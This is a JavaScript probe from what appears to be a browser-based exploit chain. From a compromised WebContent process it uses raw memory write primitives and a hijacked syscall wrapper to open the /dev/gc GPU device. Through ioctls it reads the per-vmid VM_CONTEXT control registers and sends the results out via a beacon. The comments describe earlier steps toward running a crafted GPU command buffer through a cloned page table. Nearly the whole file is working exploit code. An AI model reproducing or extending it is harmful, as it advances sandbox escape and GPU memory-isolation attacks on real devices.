// probe566 — read the per-vmid VM_CONTEXT*_CNTL registers (no submit).
//
// probe565 proved the IB page and the vmid1 PT base (0x28ed) both write and
// read back correctly, yet probe564's IB still did not execute.  The remaining
// gate is the per-vmid context enable: VM_CONTEXT1_CNTL (0x2881) bit 0
// (ENABLE_CONTEXT).  gbase_alloc_vm_space_internal only programs the PT/VA
// registers when the class argument is 2; for the WebContent class it may
// leave the context disabled, in which case the cloned PT base is inert.
//
// R0 open
// R1/R2 read 0x2880 (vmid0 CNTL)   R3/R4 read 0x2881 (vmid1)
// R5/R6 read 0x2882 (vmid2)        R7/R8 read 0x2883 (vmid3)
// R9 verdict
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
globalThis.POC_ROUNDS = 10;

let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let c = [0, 0, 0, 0];

function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function copyrr(src, dst) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000); write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src); write32(F + 0x14, 0); write32(F + 0x18, dst);
  write32(F + 0x1c, 0);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function oracle() { return Number((u64(ro) >> 8n) & 0xffffffffn) >>> 0; }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, ER];
  if (R >= 1 && R <= 8) {
    const idx = (R - 1) >> 1;
    if ((R & 1) === 1) {
      copyrr(0x2880 + idx, 0x226e);
      return [FR('fr' + idx), RD('rd' + idx), CL('cl' + idx), ER];
    }
    return [RD('cap' + idx), ER];
  }
  return [ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const n = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  if (R === 0) { fd = n(v[1]); return false; }
  if (R >= 2 && R <= 8 && (R & 1) === 0) {
    const i = (R - 2) >> 1;
    c[i] = oracle() >>> 0;
    return false;
  }
  if (R === 9) {
    const h = (x) => '0x' + (x >>> 0).toString(16);
    beacon('VERDICT', `P566|c0=${h(c[0])}|c1=${h(c[1])}|c2=${h(c[2])}|c3=${h(c[3])}` +
      `|en0=${c[0] & 1}|en1=${c[1] & 1}|en2=${c[2] & 1}|en3=${c[3] & 1}`);
    flush_beacons();
    return true;
  }
  return false;
}
function poc_finish() {}
